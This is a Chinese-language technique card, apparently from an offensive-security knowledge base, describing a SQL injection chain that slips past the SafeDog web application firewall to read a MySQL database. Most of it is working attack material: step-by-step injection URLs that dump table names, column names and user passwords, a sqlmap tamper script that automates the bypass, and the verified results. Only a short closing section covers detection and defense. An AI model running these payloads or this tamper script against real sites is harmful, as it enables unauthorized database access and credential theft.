---
id: web-generic-sqli-safedog-inline-comment-newline-info-schema
title: 安全狗 WAF SQLi 链：like「%23」谓词藏注释 + 内联注释内嵌换行隐藏 information_schema 完成整库读取
type: scenario
domain: web
path: web/generic/sqli
technique: safedog-like-percent23-inline-comment-newline-sqli
aliases:
- 安全狗 like %23 绕过
- 内联注释换行 information_schema
- from/*!--+/*%0ainformation_schema.tables*/
- 安全狗注释 fuzz 注入
- dog tamper 脚本
tags:
- sqli
- waf-bypass
- safedog
- mysql
- inline-comment
- parser-differential
- burp-intruder
- fuzz
- tamper
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V821
  verified_at: '2026-11-15T15:49:12+08:00'
  notes: 已对照全文与46张图（img_small压缩版，含引用跳号的15/20；02为kkcms无关图）核对：and/*////*/1、order/*////*/by 3/4、union/*/!*!**/select、database/*///-*/()与database/*!20553()*/、from/*!--+/*%0ainformation_schema.tables*/爆表（emails,referers,uagents,users）、like"[%23]"+/*!10440union%0aselect*/变体、tamper脚本与sqlmap security库输出均与原文/截图一致。dedup top候选为REGEXP字符类藏%23的安全狗卡，经比对既有卡无like/%0a/from内嵌换行/爆表插管理员链，判related非重复成立；dup-scan未涉及。原文未给出安全狗版本，未设affected_versions正确。未复现PoC。注意：like%23的WAF截断机制解释与既有卡同源，属合理推断。
---

## 一句话结论

在按关键字/正则匹配的安全狗上，可用两类互补技巧把 MySQL 可执行注释与 WAF 的注释截断行为错开：① `like "[%23]"` 让 WAF 把 `#` 之后整段当注释丢弃，而 MySQL 只把引号内的 `#` 当普通字符，随后用 `/*!10440union%0aselect*/`（换行代替空格）完成 UNION；② 把 `information_schema.tables` 塞进 `/*!--+/*%0a...*/` 内联注释，让 WAF 只看到 `from`，MySQL 却按「注释+换行」还原出 `from information_schema.tables`，从而一路爆库、表、列、字段。

## 原理

- **两套解析器对注释的语义不同**：安全狗在字符串层面对 `#`/`--` 做截断，认为其后是行注释；MySQL 的词法只在字符串/标识符之外才把 `#` 当注释。把 `%23` 放进 `like "[...]"` 的字符串字面量里，MySQL 视作模式字符（`-1` 不匹配该模式，查询为空集），WAF 却提前截断，看不到后面的 union/select。
- **内联注释是可执行注释**：`/*!NNNNN 内容 */` 在 MySQL 服务器版本 ≥ NNNNN 时执行注释里的内容；不写版本号则直接执行。WAF 通常把 `/*!...*/` 整体当注释，不检查内部关键字，于是可把 `union`/`select`/`from`/函数名藏进去。版本号要小于等于目标版本（本例 MySQL 5.5.53，用 10440/20553 均可）。
- **注释内嵌注释+换行**：`from/*!--+/*%0ainformation_schema.tables*/` 中 `--+` 在 MySQL 里是行注释符，`%0a` 是换行；MySQL 解析为 `from` 后跟行注释，换行结束注释，再看到 `information_schema.tables`，即「注释被换行终止」；而 WAF 对 `from` 后接 `information_schema` 的连续关键字匹配被中间的 `/*...*/` 与换行打断，从而放行。本地验证 `select /*!#\n1*/;`、`select /*!#/*\n1*/;` 均可执行，说明注释内可构造 `/**/` 与换行。
- **`union select` 中的空格也要处理**：版本注释内部用 `%0a` 代替空格（`/*!10440union%0aselect*/`），既避开 `union\s+select` 规则，又满足 MySQL 的空白语义。
- **fuzz 是工程化前置**：安全狗版本不同，可充当空白的注释组合不同；用 Burp Intruder 在关键字之间放 payload 位置，Character set 用 `*/!`（或 `/*!-/`），长度 1–5，按响应长度差异筛出可用组合，如 `/*////*/`、`/*/!*!**/`、`/*/!--**/`、`/*/-*!!*/`。函数名同理：`database/*///-*/()`、`database/*!20553()*/` 让 `database\(` 规则失配。

## 触发条件

- 目标部署按字符串/正则匹配 SQL 关键字、且对 `#`/`--` 做截断式处理的安全狗类 WAF（2022 年前后的网站安全狗 Apache 版实测）。
- 后端 MySQL，注入点为字符串上下文（`id=1'`），查询结果或报错可回显（UNION 回显）。
- WAF 对 `/*!` 版本注释不做内部解析；目标 MySQL 版本 ≥ 注释中的版本号。
- 可通过 Burp Intruder 或脚本对注释组合/版本号做差异 fuzz 校准。

## 利用步骤

1. 基线探测：`id=1' and 1=1 --+` 被拦，`id=1' and/*////*/1 --+` 放行（注释充当空白）；`true=true`、`and true=true` 因无空格/关键字规则同样失败。
2. 判断列数：`id=1' order/*////*/by 3 --+` 正常、`...by 4 --+` 报 Unknown column '4'，得到 3 列。
3. 绕过 `union select`：用 fuzz 得到注释组合，构造 `id=-1' union/*/!*!**/select 1,2,3--+`，页面回显 2/3 列。
4. 爆库：`database()` 直接被拦，改 `database/*///-*/()` 或在括号前插版本注释 `database/*!20553()*/`；版本号可在 00000–99999 内 fuzz（Intruder 5 位数字爆破时 00000 响应长度不同；`20553` 放行）。
5. 爆表：`from` 与 `information_schema` 分别被拦、连写更被拦；先用 `from/*!%23%0ainformation_schema.tables*/` 与 `from/*!%23/*%0ainformation_schema.tables*/` 均被拦，改为 `from/*!--+/*%0ainformation_schema.tables*/` 成功：
   `id=-1' union/*/!*!**/select 1,2,group_concat(table_name)from/*!--+/*%0ainformation_schema.tables*/ where table_schema='security'--+`
6. 爆列/字段同法替换 `columns`、`users`：
   `id=-1' union/*/!*!**/select 1,2,group_concat(column_name)from/*!--+/*%0ainformation_schema.columns*/ where table_name='users'--+`
   `id=-1' union/*/!*!**/select 1,2,group_concat(id,password)from/*!--+/*%0ausers*/--+`
7. like 变体：`id=-1' like "[%23]" /*!10440union select*/ 1,2,3 --+` 会被拦（union 与 select 间空格）；把空格换成换行 `/*!10440union%0aselect*/` 后放行，页面回显 2/3 列，随后按同结构替换爆库/爆表/爆列字段的 SELECT 部分。
8. 自动化：把上述替换写成 sqlmap tamper，让 sqlmap 直接跑 `--dbs` 读出 `security` 库。

## PoC

```sql
-- 1=1 / order by / union select
id=1' and/*////*/1 --+
id=1' order/*////*/by 3 --+
id=-1' union/*/!*!**/select 1,2,3--+

-- 爆库（两种函数名拆分）
id=-1' union/*/!*!**/select 1,2,database/*///-*/()--+
id=-1' union/*/!*!**/select 1,2,database/*!20553()*/--+

-- 爆表：内联注释内嵌 --+ 注释与换行
id=-1' union/*/!*!**/select%201,2,group_concat(table_name)from/*!--+/*%0ainformation_schema.tables*/ where table_schema='security'--+
-- 爆列 / 爆字段
id=-1' union/*/!*!**/select%201,2,group_concat(column_name)from/*!--+/*%0ainformation_schema.columns*/ where table_name='users'--+
id=-1' union/*/!*!**/select%201,2,group_concat(id,password)from/*!--+/*%0ausers*/--+

-- like「%23」谓词变体：%0a 代替空格
id=-1' like "[%23]" /*!10440union%0aselect*/ 1,2,3 --+
```

```python
# sqlmap tamper 的核心替换（文件名可自取，如 dog.py）
def tamper(payload, **kwargs):
    payload = payload.replace('AND', '/*!10000AND*/')
    payload = payload.replace('OR', '/*!10000OR*/')
    payload = payload.replace('ORDER BY', 'ORDER/*////*/BY')
    payload = payload.replace('()', '/*!20553()*/')
    payload = payload.replace('UNION SELECT', 'UNION/*/!*!**/SELECT')
    payload = payload.replace('information_schema.tables', '/*!%23%0ainformation_schema.tables*/')
    return payload
```

- 实测结果：`order by 3` 正常、`by 4` 报 Unknown column；`union ... select 1,2,3` 回显 2/3；`database/*///-*/()` 与 `database/*!20553()*/` 均回显库名 `security`；`from/*!--+/*%0ainformation_schema.tables*/` 回显表 `emails,referers,uagents,users`；like 变体回显 2/3 列；sqlmap 输出 `available databases [1]: security`。

## 变体与关联

- 变体：`1=1` 可用内联注释版本门构造 `/*!000001*/=/*!000001*/`（MySQL 版本 ≥ 0.00.01 时两侧都执行成 1，WAF 视作注释）。
- 变体：注释组合可换 `/*//--**/`、`/*/!--**/`、`/*/-*!!*/`；版本注释号按目标版本调整；`from` 后的内联注释也可用 `%23%0a` 形式（本例被拦，`--+/*%0a` 生效）。
- 关联：安全狗注释填充 fuzz 与 REGEXP `[x%23]` 解析差异见 [[web-generic-sqli-safedog-comment-parser-differential-regexp]]（本卡的 like 变体与 `from` 内嵌换行是其未覆盖的手法）；AI WAF 下的版本注释绕过见 [[web-generic-sqli-ai-waf-mysql-versioned-comment-bypass]]；关键字拆分类见 [[web-generic-sqli-keyword-double-write-bypass]]。
- 边界：若 WAF 升级为词法/语法分析、对 `/*!` 内部内容先解析，或对 like/REGEXP 字面量内的 `#` 单独建模，本链失效；`%0a`/`--+` 内嵌换行依赖 MySQL 把行注释在换行处终止的行为。

## 检测与防御

- 检测：请求参数中出现 `like "..."`/`REGEXP "..."` 且字面量内含 `%23`；`/*!` 版本注释、注释内部再嵌 `/*` 或 `%0a`/`--`；`from` 与 `information_schema` 之间夹注释或换行；同一参数短时间内大量变化注释组合与版本号的 fuzz 特征。
- 防御（WAF）：先做 SQL 词法与语法解析再检测，正确识别版本注释/行注释/字符串字面量边界；对 `%23`、`--`、`/*!` 组合与信息库访问统一告警；对参数做规范化后二次检测。
- 防御（应用）：参数化查询/预编译；数据库账号最小权限，限制 `information_schema` 访问；统一错误页，避免回显差异。
- 响应：按日志还原 URL 解码前后的完整 payload，排查同源 UNION 读取与 information_schema 访问；升级 WAF 规则后复测本链。
